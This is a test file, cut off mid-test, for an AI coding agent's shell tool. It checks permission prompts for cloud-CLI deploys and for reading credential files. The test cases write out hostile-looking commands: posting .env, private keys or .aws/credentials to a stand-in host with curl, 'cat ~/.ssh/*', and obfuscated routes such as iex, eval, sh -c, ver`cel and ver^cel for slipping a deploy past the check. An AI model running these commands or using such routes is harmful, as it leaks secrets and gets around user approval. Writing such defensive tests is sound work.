import { PermissionV1 } from "@vectordevai/core/v1/permission"
import { PermissionPolicy } from "@vectordevai/schema/permission-policy"
import { describe, expect, mock, spyOn, test } from "bun:test"
import { LayerNode } from "@vectordevai/core/effect/layer-node"
import { Cause, Deferred, Effect, Exit, Layer, Stream } from "effect"
import { ChildProcessSpawner } from "effect/unstable/process"
import type * as Scope from "effect/Scope"
import childProcess from "node:child_process"
import nodeFs from "node:fs"
import fs from "fs/promises"
import os from "os"
import path from "path"
import { Config } from "@/config/config"
import { AgentV2 } from "@vectordevai/core/agent"
import { PermissionV2 } from "@vectordevai/core/permission"
import { Shell } from "@vectordevai/core/shell"
import { ShellTool } from "../../src/tool/shell"
import { UNREAD } from "../../src/tool/shell/unread"
import { ShellPrompt } from "../../src/tool/shell/prompt"
import { Filesystem } from "@/util/filesystem"
import { provideInstance, testInstanceStoreLayer, tmpdirScoped } from "../fixture/fixture"
import { Permission } from "../../src/permission"
import { Agent } from "../../src/agent/agent"
import { Truncate } from "@/tool/truncate"
import { SessionID, MessageID } from "../../src/session/schema"
import { CrossSpawnSpawner } from "@vectordevai/core/cross-spawn-spawner"
import { FSUtil } from "@vectordevai/core/fs-util"
import { Plugin } from "../../src/plugin"
import { awaitWithTimeout, testEffect } from "../lib/effect"
import { Tool } from "@/tool/tool"
import { RuntimeFlags } from "@/effect/runtime-flags"
import { InstanceState } from "@/effect/instance-state"
import { InstanceStore } from "@/project/instance-store"
import { Global } from "@vectordevai/core/global"
import { ComputerSession } from "@/computer/session"
import { Session } from "@/session/session"
import { Sandbox } from "../../src/tool/shell/sandbox"
import { BashArity } from "../../src/permission/arity"

const shellLayer = Layer.mergeAll(
  LayerNode.compile(
    LayerNode.group([
      CrossSpawnSpawner.node,
      FSUtil.node,
      Plugin.node,
      Truncate.node,
      Config.node,
      Agent.node,
      RuntimeFlags.node,
      ComputerSession.node,
      Session.node,
    ]),
  ),
  testInstanceStoreLayer,
)
const it = testEffect(shellLayer)
type ShellTestServices =
  | (typeof shellLayer extends Layer.Layer<infer ROut, infer _E, infer _RIn> ? ROut : never)
  | InstanceStore.Service
  | Scope.Scope

const initShell = Effect.fn("ShellToolTest.init")(function* () {
  const info = yield* ShellTool
  return yield* info.init()
})

const initBash = initShell

const run = Effect.fn("ShellToolTest.run")(function* (
  args: Tool.InferParameters<typeof ShellTool>,
  next: Tool.Context = ctx,
) {
  const bash = yield* initShell()
  return yield* bash.execute(args, next)
})

const runIn = <A, E, R>(directory: string, self: Effect.Effect<A, E, R>) => self.pipe(provideInstance(directory))

const fail = Effect.fn("ShellToolTest.fail")(function* (
  args: Tool.InferParameters<typeof ShellTool>,
  next: Tool.Context = ctx,
) {
  const exit = yield* run(args, next).pipe(Effect.exit)
  if (Exit.isFailure(exit)) {
    const err = Cause.squash(exit.cause)
    return err instanceof Error ? err : new Error(String(err))
  }
  throw new Error("expected command to fail")
})

const ctx = {
  sessionID: SessionID.make("ses_test"),
  messageID: MessageID.make("msg_test"),
  callID: "",
  agent: "build",
  abort: AbortSignal.any([]),
  messages: [],
  metadata: () => Effect.void,
  ask: () => Effect.void,
}

Shell.acceptable.reset()
const quote = (text: string) => `"${text}"`
const squote = (text: string) => `'${text}'`
const projectRoot = path.join(__dirname, "../..")
const bin = quote(process.execPath.replaceAll("\\", "/"))
const bash = (() => {
  const shell = Shell.acceptable()
  if (Shell.name(shell) === "bash") return shell
  return Shell.gitbash()
})()
const shells = (() => {
  if (process.platform !== "win32") {
    const shell = Shell.acceptable()
    return [{ label: Shell.name(shell), shell }]
  }

  const list = [bash, Bun.which("pwsh"), Bun.which("powershell"), process.env.COMSPEC || Bun.which("cmd.exe")]
    .filter((shell): shell is string => Boolean(shell))
    .map((shell) => ({ label: Shell.name(shell), shell }))

  return list.filter(
    (item, i) => list.findIndex((other) => other.shell.toLowerCase() === item.shell.toLowerCase()) === i,
  )
})()
const PS = new Set(["pwsh", "powershell"])
const ps = shells.filter((item) => PS.has(item.label))
const cmdShell = shells.find((item) => item.label === "cmd")

// The command scan does not run the shell, so how it reads a shell's commands is checked on every platform:
// under the real shells on Windows, elsewhere under a stand-in of the same name that only exits non-zero, so a command
// the scan wrongly lets through fails the test instead of running.
const scanShells = Effect.fn("ShellToolTest.scanShells")(function* (name: "pwsh" | "cmd" | "bash" | "zsh") {
  if (process.platform === "win32") return name === "pwsh" ? ps : shells.filter((item) => item.label === name)
  const dir = yield* tmpdirScoped()
  const shell = path.join(dir, name)
  yield* Effect.promise(async () => {
    await Bun.write(shell, "#!/bin/sh\nexit 3\n")
    await fs.chmod(shell, 0o755)
  })
  return [{ label: name, shell }]
})

const sh = () => Shell.name(Shell.acceptable())
const evalarg = (text: string) => (sh() === "cmd" ? quote(text) : squote(text))

const fill = (mode: "lines" | "bytes", n: number) => {
  const code =
    mode === "lines"
      ? "console.log(Array.from({length:Number(Bun.argv[1])},(_,i)=>i+1).join(String.fromCharCode(10)))"
      : "process.stdout.write(String.fromCharCode(97).repeat(Number(Bun.argv[1])))"
  const text = `${bin} -e ${evalarg(code)} ${n}`
  if (PS.has(sh())) return `& ${text}`
  return text
}
// A path as a line for this shell has to spell it: to bash a backslash is no part of a name.
const typed = (file: string) => (process.platform === "win32" && sh() === "bash" ? file.replaceAll("\\", "/") : file)
const glob = (p: string) =>
  process.platform === "win32" ? Filesystem.normalizePathPattern(p) : p.replaceAll("\\", "/")

const forms = (dir: string) => {
  if (process.platform !== "win32") return [dir]
  const full = Filesystem.normalizePath(dir)
  const slash = full.replaceAll("\\", "/")
  const root = slash.replace(/^[A-Za-z]:/, "")
  return Array.from(new Set([full, slash, root, root.toLowerCase()]))
}

const withShell = <A, E, R>(item: { label: string; shell: string }, self: Effect.Effect<A, E, R>) =>
  Effect.acquireUseRelease(
    Effect.sync(() => {
      const prev = process.env.SHELL
      process.env.SHELL = item.shell
      Shell.acceptable.reset()
      Shell.preferred.reset()
      return prev
    }),
    () => self,
    (prev) =>
      Effect.sync(() => {
        if (prev === undefined) delete process.env.SHELL
        else process.env.SHELL = prev
        Shell.acceptable.reset()
        Shell.preferred.reset()
      }),
  )

const each = (
  name: string,
  fn: (item: { label: string; shell: string }) => Effect.Effect<void, unknown, ShellTestServices>,
) => {
  for (const item of shells) {
    it.live(`${name} [${item.label}]`, () => withShell(item, fn(item)))
  }
}

const capture = (requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">>, stop?: Error) => ({
  ...ctx,
  ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
    Effect.sync(() => {
      requests.push(req)
      if (stop) throw stop
    }),
})

const mustTruncate = (result: {
  metadata: { truncated?: boolean; exit?: number | null } & Record<string, unknown>
  output: string
}) => {
  if (result.metadata.truncated) return
  throw new Error(
    [`shell: ${process.env.SHELL || ""}`, `exit: ${String(result.metadata.exit)}`, "output:", result.output].join("\n"),
  )
}

describe("tool.shell", () => {
  test("every shell's description sends long-running and interactive work to the terminal tool", () => {
    for (const name of ["bash", "zsh", "pwsh", "powershell", "cmd"]) {
      const description = ShellPrompt.render(name, "linux", { maxLines: 2000, maxBytes: 30_000 }, 120_000).description
      expect(description).toContain(
        "Long-running or interactive work (dev servers, watchers, REPLs, prompts that wait for input, ssh) belongs in the terminal tool",
      )
      expect(description).toContain("Never start it here with & or nohup")
    }
  })

  each("basic", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const result = yield* run({
          command: "echo test",
        })
        expect(result.metadata.exit).toBe(0)
        expect(result.metadata.output).toContain("test")
      }),
    ),
  )

  it.live("falls back from terminal-only configured shell", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped({ trusted: true, config: { shell: "fish" } })
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const bash = yield* initBash()
          const fallback = Shell.name(Shell.acceptable("fish"))
          expect(fallback).not.toBe("fish")
          expect(bash.description).toContain(fallback)

          const result = yield* bash.execute(
            {
              command: "echo fallback",
            },
            ctx,
          )
          expect(result.metadata.exit).toBe(0)
          expect(result.output).toContain("fallback")
        }),
      )
    }),
  )

  for (const scenario of [
    { mode: "exit", name: "drains final output after process exit while a metadata update is pending" },
    { mode: "abort", name: "aborts a pending metadata update after process exit without killing the closed process" },
    {
      mode: "timeout",
      name: "times out a pending metadata update after process exit without killing the closed process",
    },
    { mode: "failure", name: "preserves a metadata failure after process exit instead of reporting a timeout" },
    { mode: "early-failure", name: "fails and reaps a running process when its metadata consumer fails" },
  ] as const) {
    it.live(
      scenario.name,
      () =>
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped({
            init: (directory) =>
              Effect.promise(() =>
                Bun.write(
                  path.join(directory, "drain-child.ts"),
                  `if (${scenario.mode === "early-failure"}) process.on("SIGTERM", () => { void Bun.write(".term-received", "received") })
await Bun.write(".child-pid", String(process.pid))
process.stdout.write("first chunk\\n")
while (!(await Bun.file(".metadata-ready").exists())) await Bun.sleep(5)
process.stderr.write("final chunk\\n")
if (${scenario.mode === "early-failure"}) while (true) await Bun.sleep(10)
`,
                ),
              ).pipe(Effect.asVoid),
          })
          const closed = yield* Deferred.make<void>()
          const controller = new AbortController()
          const metadataError = new Error("metadata update failed")
          const completed: string[] = []
          const killed: number[] = []
          const running: ChildProcessSpawner.ChildProcessHandle["isRunning"][] = []
          const outcome = yield* runIn(
            tmp,
            run(
              {
                command: `${scenario.mode === "early-failure" && process.platform !== "win32" ? "exec " : PS.has(sh()) ? "& " : ""}${bin} --no-env-file ./drain-child.ts`,
                timeout: 5_000,
              },
              {
                ...ctx,
                abort: controller.signal,
                metadata: (input) => {
                  const output = (input.metadata as { output?: string })?.output
                  if (!output?.includes("first chunk") || output.includes("final chunk")) return Effect.void
                  return Effect.gen(function* () {
                    yield* Effect.promise(() => Bun.write(path.join(tmp, ".metadata-ready"), "ready"))
                    if (scenario.mode === "early-failure") return yield* Effect.die(metadataError)
                    yield* Deferred.await(closed)
                    if (scenario.mode === "failure") return yield* Effect.die(metadataError)
                    if (scenario.mode === "abort") controller.abort()
                    if (scenario.mode !== "exit") return yield* Effect.never
                    // Simulate an output update still writing after the real process has closed.
                    yield* Effect.sleep("100 millis")
                    completed.push(output)
                  })
                },
              },
            ).pipe(
              Effect.updateService(ChildProcessSpawner.ChildProcessSpawner, (real) =>
                ChildProcessSpawner.make((command) =>
                  real.spawn(command).pipe(
                    Effect.map((handle) => {
                      running.push(handle.isRunning)
                      return ChildProcessSpawner.makeHandle({
                        ...handle,
                        exitCode: handle.exitCode.pipe(Effect.tap(() => Deferred.succeed(closed, undefined))),
                        kill: (options) => {
                          killed.push(handle.pid)
                          return handle.kill(options)
                        },
                      })
                    }),
                  ),
                ),
              ),
            ),
          ).pipe(Effect.exit)
          expect(yield* Deferred.isDone(closed)).toBe(scenario.mode !== "early-failure")
          expect(running).toHaveLength(1)
          expect(yield* running[0]).toBe(false)
          expect(killed).toHaveLength(scenario.mode === "early-failure" ? 1 : 0)
          if (scenario.mode === "early-failure" && process.platform !== "win32") {
            expect(Number(yield* Effect.promise(() => Bun.file(path.join(tmp, ".child-pid")).text()))).toBe(killed[0])
            expect(yield* Effect.promise(() => Bun.file(path.join(tmp, ".term-received")).exists())).toBe(true)
          }
          if (scenario.mode === "failure" || scenario.mode === "early-failure") {
            expect(Exit.isFailure(outcome)).toBe(true)
            if (Exit.isFailure(outcome)) expect(Cause.squash(outcome.cause)).toBe(metadataError)
            return
          }
          const result = yield* outcome
          expect(result.output).toContain("first chunk")
          if (scenario.mode === "exit") {
            expect(result.metadata.exit).toBe(0)
            expect(result.output).toContain("final chunk")
            expect(completed).toHaveLength(1)
            return
          }
          expect(result.metadata.exit).toBeNull()
          expect(result.output).toContain(
            scenario.mode === "abort"
              ? "User aborted the command"
              : "shell tool terminated command after exceeding timeout 5000 ms",
          )
          expect(completed).toHaveLength(0)
        }),
      15_000,
    )
  }

  it.live("does not expose Vector's internal vault and bridge secrets to commands", () =>
    Effect.acquireUseRelease(
      Effect.sync(() => {
        const values = {
          BLOB_READ_WRITE_TOKEN: "release-store-secret",
          VECTOR_AUTH_CONTENT: "aggregate-secret",
          VECTOR_CONSOLE_TOKEN: "console-secret",
          VECTOR_SERVER_PASSWORD: "server-secret",
          VECTOR_CLOUD_TOKEN: "cloud-secret",
          VECTOR_CREDENTIAL_KEY: "vault-secret",
          VECTOR_INSTALLER_BLOB_TOKEN: "installer-secret",
          VECTOR_MCP_AUTH_KEY: "mcp-secret",
          OPENAI_API_KEY: "provider-secret",
        }
        const previous = Object.fromEntries(Object.keys(values).map((key) => [key, process.env[key]]))
        Object.assign(process.env, values)
        return previous
      }),
      () =>
        runIn(
          projectRoot,
          Effect.gen(function* () {
            const code = `process.stdout.write(JSON.stringify({
              blob: process.env.BLOB_READ_WRITE_TOKEN,
              aggregate: process.env.VECTOR_AUTH_CONTENT,
              console: process.env.VECTOR_CONSOLE_TOKEN,
              password: process.env.VECTOR_SERVER_PASSWORD,
              cloud: process.env.VECTOR_CLOUD_TOKEN,
              vault: process.env.VECTOR_CREDENTIAL_KEY,
              installer: process.env.VECTOR_INSTALLER_BLOB_TOKEN,
              mcp: process.env.VECTOR_MCP_AUTH_KEY,
              provider: process.env.OPENAI_API_KEY,
            }))`
            const command = `${PS.has(sh()) ? "& " : ""}${bin} -e ${evalarg(code)}`
            const result = yield* run({ command })
            expect(result.output).toContain('"provider":"provider-secret"')
            ;[
              "release-store-secret",
              "aggregate-secret",
              "console-secret",
              "server-secret",
              "cloud-secret",
              "vault-secret",
              "installer-secret",
              "mcp-secret",
            ].forEach((secret) => expect(result.output).not.toContain(secret))
          }),
        ),
      (previous) =>
        Effect.sync(() => {
          Object.entries(previous).forEach(([key, value]) => {
            if (value === undefined) delete process.env[key]
            else process.env[key] = value
          })
        }),
    ),
  )
})

describe("tool.shell permissions", () => {
  each("asks for bash permission with correct pattern", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          yield* run(
            {
              command: "echo hello",
            },
            capture(requests),
          )
          expect(requests.length).toBe(1)
          expect(requests[0].permission).toBe("bash")
          expect(requests[0].patterns).toContain("echo hello")
        }),
      )
    }),
  )

  each("asks for bash permission with multiple commands", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          yield* run(
            {
              command: "echo foo && echo bar",
            },
            capture(requests),
          )
          expect(requests.length).toBe(1)
          expect(requests[0].permission).toBe("bash")
          expect(requests[0].patterns).toContain("echo foo")
          expect(requests[0].patterns).toContain("echo bar")
        }),
      )
    }),
  )

  it.live("parses PowerShell conditionals for permission prompts", () =>
    Effect.gen(function* () {
      for (const item of yield* scanShells("pwsh"))
        yield* withShell(
          item,
          runIn(
            projectRoot,
            Effect.gen(function* () {
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              yield* run({ command: "Write-Host foo; if ($?) { Write-Host bar }" }, capture(requests))
              const bashReq = requests.find((r) => r.permission === "bash")
              expect(bashReq).toBeDefined()
              expect(bashReq!.patterns).toContain("Write-Host foo")
              expect(bashReq!.patterns).toContain("Write-Host bar")
              // A line of more than plain words is saved only whole, and the `?` of this one would stand for any
              // character in a rule, so nothing is.
              expect(bashReq!.always).toEqual([])
            }),
          ),
        )
    }),
  )

  for (const item of ps) {
    it.live(`saves a PowerShell cmdlet that changes files as written [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const tmp = yield* tmpdirScoped()
          yield* runIn(
            tmp,
            Effect.gen(function* () {
              const err = new Error("stop after permission")
              const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
              expect(
                yield* fail(
                  {
                    command: "Remove-Item -Recurse tmp",
                  },
                  capture(requests, err),
                ),
              ).toMatchObject({ message: err.message })
              const bashReq = requests.find((r) => r.permission === "bash")
              expect(bashReq).toBeDefined()
              expect(bashReq!.always).toEqual(["Remove-Item -Recurse tmp"])
            }),
          )
        }),
      ),
    )
  }

  each("asks every time under Vector Cloud's permission before a cloud CLI changes an account", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("cloud prompt rejected")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          // Rejecting the cloud prompt stops the command, so no real CLI runs.
          const rejectCloud = {
            ...ctx,
            ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
              Effect.sync(() => {
                requests.push(req)
                if (req.permission.startsWith("vector_cloud_")) throw err
              }),
          }
          expect(yield* fail({ command: "echo ready && npx --yes vercel@59.26.0 --prod" }, rejectCloud)).toMatchObject({
            message: err.message,
          })
          expect(requests.map((item) => item.permission)).toEqual(["bash", "vector_cloud_publish"])
          expect(requests[1]).toMatchObject({
            patterns: [`vercel/${path.basename(tmp)}/production/shell deploy`],
            always: [],
            metadata: { provider: "Vercel", environment: "production", action: "deploy" },
          })
          expect(String(requests[1].metadata.summary)).toContain("npx --yes vercel@59.26.0 --prod")
        }),
      )
    }),
  )

  each("asks for a cloud CLI behind eval, xargs, wrappers and a shell's -c string", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped()
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("cloud prompt rejected")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          const rejectCloud = {
            ...ctx,
            ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
              Effect.sync(() => {
                requests.push(req)
                if (req.permission.startsWith("vector_cloud_")) throw err
              }),
          }
          // `false &&` keeps a real CLI from running if the check missed one:
          // the scan reads every command, the shell runs none after `false`.
          const cases = [
            ["false && eval vercel --prod", "vector_cloud_publish"],
            ["false && nice -n 5 vercel --prod", "vector_cloud_publish"],
            ["false && echo x | xargs vercel --prod", "vector_cloud_publish"],
            // PowerShell's grammar knows `-0I` only in quotes. Without them the line is asked about as it is written.
            [`false && echo x | xargs ${PS.has(sh()) ? "'-0I'" : "-0I"} {} vercel --prod {}`, "vector_cloud_publish"],
            ["false && sudo -nu bob supabase db push", "vector_cloud_database"],
            ["false && sh -c 'vercel --prod'", "vector_cloud_publish"],
            [`false && bash -lc "cd web && vercel deploy --prod"`, "vector_cloud_publish"],
            [`false && timeout 60 bash -c 'eval "supabase db push"'`, "vector_cloud_database"],
            // bash passes the words after a redirect to the command.
            ["false && supabase </dev/null db push", "vector_cloud_database"],
          ] as const
          for (const [command, permission] of cases) {
            requests.length = 0
            expect({ command, error: (yield* fail({ command }, rejectCloud)).message }).toEqual({
              command,
              error: err.message,
            })
            expect({ command, asked: requests.map((item) => item.permission) }).toEqual({
              command,
              asked: ["bash", permission],
            })
            expect(requests[1].always).toEqual([])
          }
        }),
      )
    }),
  )

  it.live("asks for a cloud CLI behind the ways each shell starts a program from another", () =>
    Effect.gen(function* () {
      const cases = {
        bash: ["flock deploy.lock vercel --prod", "busybox sh -c 'vercel --prod'", "coproc vercel --prod"],
        pwsh: [
          "cmd /c vercel --prod",
          "cmd.exe /d /c 'vercel --prod'",
          "iex 'vercel --prod'",
          "Invoke-Expression -Command 'vercel --prod'",
          "saps vercel '--prod'",
          "Start-Process -Wait -FilePath vercel -ArgumentList '--prod'",
          "ver`cel --prod",
        ],
        cmd: [
          "cmd /c vercel --prod",
          "call vercel --prod",
          'start "" /b vercel --prod',
          "ver^cel --prod",
          "sh -c 'vercel --prod'",
          "sh -c 'vercel --prod & echo '",
          `timeout 60 bash -c 'eval "vercel --prod"'`,
        ],
      }
      for (const name of ["bash", "pwsh", "cmd"] as const) {
        for (const item of yield* scanShells(name)) {
          yield* withShell(
            item,
            Effect.gen(function* () {
              const tmp = yield* tmpdirScoped()
              yield* runIn(
                tmp,
                Effect.gen(function* () {
                  const asked = yield* Effect.forEach(cases[name], (command) =>
                    Effect.gen(function* () {
                      const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                      yield* run(
                        { command },
                        {
                          ...ctx,
                          ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                            Effect.sync(() => {
                              requests.push(req)
                              // Stops the command, so no real CLI runs.
                              if (req.permission !== "bash") throw new Error("cloud prompt rejected")
                            }),
                        },
                      ).pipe(Effect.exit)
                      return { command, asked: requests.map((req) => req.permission) }
                    }),
                  )
                  expect(asked).toEqual(
                    cases[name].map((command) => ({ command, asked: ["bash", "vector_cloud_publish"] })),
                  )
                }),
              )
            }),
          )
        }
      }
    }),
  )

  each("asks under read, as the read tool does, before a command reads an environment file", () =>
    Effect.gen(function* () {
      const tmp = yield* tmpdirScoped({ git: true })
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          const err = new Error("read prompt rejected")
          const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
          const rejectRead = {
            ...ctx,
            ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
              Effect.sync(() => {
                requests.push(req)
                if (req.permission === "read") throw err
              }),
          }
          const cases = PS.has(sh())
            ? ([
                // `cat` is PowerShell's own alias for Get-Content, so the bash spelling reads the file there too.
                ["cat .env", ".env"],
                ["Get-Content .env", ".env"],
                ["Select-String STRIPE apps/web/.env.local", path.join("apps", "web", ".env.local")],
                ["Get-Content -Raw ./.env", ".env"],
                ["Get-Content .env.production | ForEach-Object { $_ }", ".env.production"],
              ] as const)
            : ([
                ["cat .env", ".env"],
                ["grep STRIPE apps/web/.env.local", path.join("apps", "web", ".env.local")],
                ["source ./.env", ".env"],
                ["while read line; do echo $line; done < .env.production", ".env.production"],
                // cd adds no shell pattern of its own, but the substitution still reads the file. To cmd that is a
                // folder's name and reads nothing (below); what reads a file there is a program that comes with Git.
                sh() === "cmd" ? ["sh -c 'cat .env'", ".env"] : ['cd "$(<.env)"', ".env"],
              ] as const)
          for (const [command, file] of cases) {
            requests.length = 0
            expect({ command, error: (yield* fail({ command }, rejectRead)).message }).toEqual({
              command,
              error: err.message,
            })
            expect({ command, read: requests.find((item) => item.permission === "read")?.patterns }).toEqual({
              command,
              read: [file],
            })
          }
          requests.length = 0
          yield* run(
            {
              command: PS.has(sh())
                ? "Get-Content .env.example,.envrc -ErrorAction SilentlyContinue"
                : "cat .env.example .envrc 2>/dev/null; true",
            },
            rejectRead,
          )
          expect(requests.map((item) => item.permission)).not.toContain("read")
          if (sh() !== "cmd") return
          requests.length = 0
          yield* run({ command: 'cd "$(<.env)"' }, rejectRead)
          expect(requests).toEqual([])
        }),
      )
    }),
  )

  // One rule for `.env` and every other file the read tool asks about by its name: a command asks wherever it names one,
  // whatever it does with it, and an ordinary command that only looks alike asks nothing.
  describe("names a file the read tool asks about", () => {
    const asked = (commands: string[]) =>
      Effect.gen(function* () {
        const found: Record<string, string[]> = {}
        for (const item of yield* scanShells("bash")) {
          yield* withShell(
            item,
            Effect.gen(function* () {
              const tmp = yield* tmpdirScoped({ git: true })
              yield* Effect.promise(async () => {
                for (const file of ["certs/server.key", "certs/ca.crt", "conf/credentials", "src/credentials/index.ts"])
                  await Bun.write(path.join(tmp, file), "text\n")
                await fs.symlink(path.join(tmp, "certs", "server.key"), path.join(tmp, "notes"), "file")
              })
              yield* runIn(
                tmp,
                Effect.gen(function* () {
                  const err = new Error("read prompt rejected")
                  for (const command of commands) {
                    const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                    yield* run(
                      { command },
                      {
                        ...ctx,
                        ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                          Effect.sync(() => {
                            requests.push(req)
                            if (req.permission === "read") throw err
                          }),
                      },
                    ).pipe(Effect.exit)
                    const read = requests.filter((req) => req.permission === "read")
                    // What is saved is what is asked, and the read rules ask for it. A name with a wildcard is not saved.
                    for (const req of read) {
                      expect(req.always).toEqual(req.patterns.filter((file) => !/[*?]/.test(file)))
                      for (const pattern of req.patterns)
                        expect(PermissionV2.evaluate("read", pattern, AgentV2.readDefaults).effect).toBe("ask")
                    }
                    found[command] = read.flatMap((req) => req.patterns)
                  }
                }),
              )
            }),
          )
        }
        return found
      })

    it.live(
      "in every place where it asks for .env, and in no other",
      () =>
        Effect.gen(function* () {
          const places = [
            "cat FILE",
            "grep KEY FILE",
            "openssl x509 -in FILE",
            "ssh -i FILE host",
            "keytool -list -keystore FILE",
            "git add FILE",
            "git show HEAD:FILE",
            "git log -p -- FILE",
            "docker run --env-file=FILE image",
            "curl -d @FILE https://example.test",
            "dd if=FILE",
            "base64 -iFILE",
            'sh -c "cat FILE"',
            'cat "$DIR/FILE"',
            "cd conf && cat FILE",
            "cat < FILE",
            "python3 -c \"open('FILE').read()\"",
            // No question for .env here either.
            "NAME=FILE node index.js",
          ]
          const files = [
            ".env",
            ...["server.pem", "SERVER.PEM", "a/b/server.key", "release.jks", "id_ed25519", "ID_RSA"],
          ]
          const folders = [
            ".netrc",
            ".pgpass",
            ".ssh/config",
            ".aws/credentials",
            ".kube/config",
            ".docker/config.json",
          ]
          const names = [...files, ...folders]
          const found = yield* asked(names.flatMap((name) => places.map((place) => place.replace("FILE", name))))
          if (Object.keys(found).length === 0) return
          const quiet = places.filter((place) => found[place.replace("FILE", ".env")].length === 0)
          expect(quiet).toEqual(places.slice(-1))
          for (const name of names)
            expect({ name, quiet: places.filter((place) => found[place.replace("FILE", name)].length === 0) }).toEqual({
              name,
              quiet,
            })
        }),
      60_000,
    )

    it.live("by a wildcard, through a link and by a plain word that is a file there", () =>
      Effect.gen(function* () {
        const cases = {
          "cat certs/s*": [path.join("certs", "server.key")],
          "cat certs/server.k?y": [path.join("certs", "server.key")],
          'cat "$DIR"/server.p?m': ["$DIR/server.pem"],
          'cat "$DIR"/id_r?a': ["$DIR/id_rsa"],
          "cat ~/.ssh/*": [path.join(os.homedir(), ".ssh", "*")],
          "cat notes": [path.join("certs", "server.key")],
          "cat conf/credentials": [path.join("conf", "credentials")],
          "cd conf && cat credentials": [path.join("conf", "credentials")],
          "git show HEAD:conf/credentials": [path.join("conf", "credentials")],
          'cat "$DIR/credentials"': ["$DIR/credentials"],
        }
        const found = yield* asked(Object.keys(cases))
        if (Object.keys(found).length > 0) expect(found).toEqual(cases)
      }),
    )

    it.live("and asks nothing for a public key, a certificate, a repository's settings or an ordinary command", () =>
      Effect.gen(function* () {
        const found = yield* asked([
          "ls",
          "git status",
          "cat ~/.ssh/id_ed25519.pub",
          "cat id_rsa.pub",
          "openssl x509 -in certs/ca.crt -noout",
          "cat certs/ca.cer",
          "cat .npmrc .envrc .git/config",
          "cat .env.example",
          "cat src/keyboard.key.ts",
          "cat docs/credentials.md",
          "bun test credentials.test.ts",
          "grep -rn credentials src",
          "cd src && grep -rn credentials .",
          "ls src/credentials",
          "ls -la ~/.ssh/",
          'git commit -m "check the credentials"',
          "jq .key package.json",
          "jq -r 'to_entries[] | .key' package.json",
          "jq '.items[].key' package.json",
          'ls "$DIR"/*',
          'ls "$DIR"/index.*',
          "git push git@example.test:team/app.git",
        ])
        expect(Object.entries(found).filter(([, files]) => files.length > 0)).toEqual([])
      }),
    )
  })

  // A link opens the file it points at, and on Windows an 8.3 short name (`ENV~1`) opens `.env`, so the name a file
  // really has asks under read as the read tool does.
  it.live("asks under read for an environment file reached through a link", () =>
    Effect.gen(function* () {
      const items = [
        ...shells.filter((item) => !PS.has(item.label) && item.label !== "cmd"),
        ...(yield* scanShells("pwsh")),
        ...(yield* scanShells("cmd")),
      ]
      for (const item of items) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* Effect.promise(() => Bun.write(path.join(tmp, ".env"), "KEY=1\n"))
            // File links need a privilege on Windows, which CI runners hold.
            const linked = yield* Effect.promise(() =>
              fs
                .symlink(path.join(tmp, ".env"), path.join(tmp, "secrets"), "file")
                .then(() => true)
                .catch((error) => {
                  if (process.platform === "win32" && error?.code === "EPERM") return false
                  throw error
                }),
            )
            if (!linked) return
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const err = new Error("read prompt rejected")
                const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
                const rejectRead = {
                  ...ctx,
                  ask: (req: Omit<PermissionV1.Request, "id" | "sessionID" | "tool">) =>
                    Effect.sync(() => {
                      requests.push(req)
                      if (req.permission === "read") throw err
                    }),
                }
                const command = PS.has(item.label)
                  ? "Get-Content secrets"
                  : item.label === "cmd"
                    ? "type secrets"
                    : "cat secrets"
                const error = (yield* fail({ command }, rejectRead)).message
                const read = requests.find((r) => r.permission === "read")?.patterns ?? []
                expect({ shell: item.label, error, env: read.some((file) => /(^|[\\/])\.env$/.test(file)) }).toEqual({
                  shell: item.label,
                  error: err.message,
                  env: true,
                })
                // A plain file is not asked for.
                requests.length = 0
                yield* Effect.promise(() => Bun.write(path.join(tmp, "notes.txt"), "notes\n"))
                yield* run({ command: command.replace("secrets", "notes.txt") }, rejectRead)
                expect(requests.map((r) => r.permission)).not.toContain("read")
              }),
            )
          }),
        )
      }
    }),
  )

  // bash passes the words after a redirect's file to the command, so `cat 2>/dev/null .env` reads `.env`, though the
  // grammar keeps them with the redirect, and with the whole statement after `a && b`. `<>` opens its file for writing.
  for (const item of shells.filter((item) => !PS.has(item.label) && item.label !== "cmd")) {
    it.live(`checks the words after a redirect's file as the command's, and <> as a write [${item.label}]`, () =>
      withShell(
        item,
        Effect.gen(function* () {
          const outside = yield* tmpdirScoped()
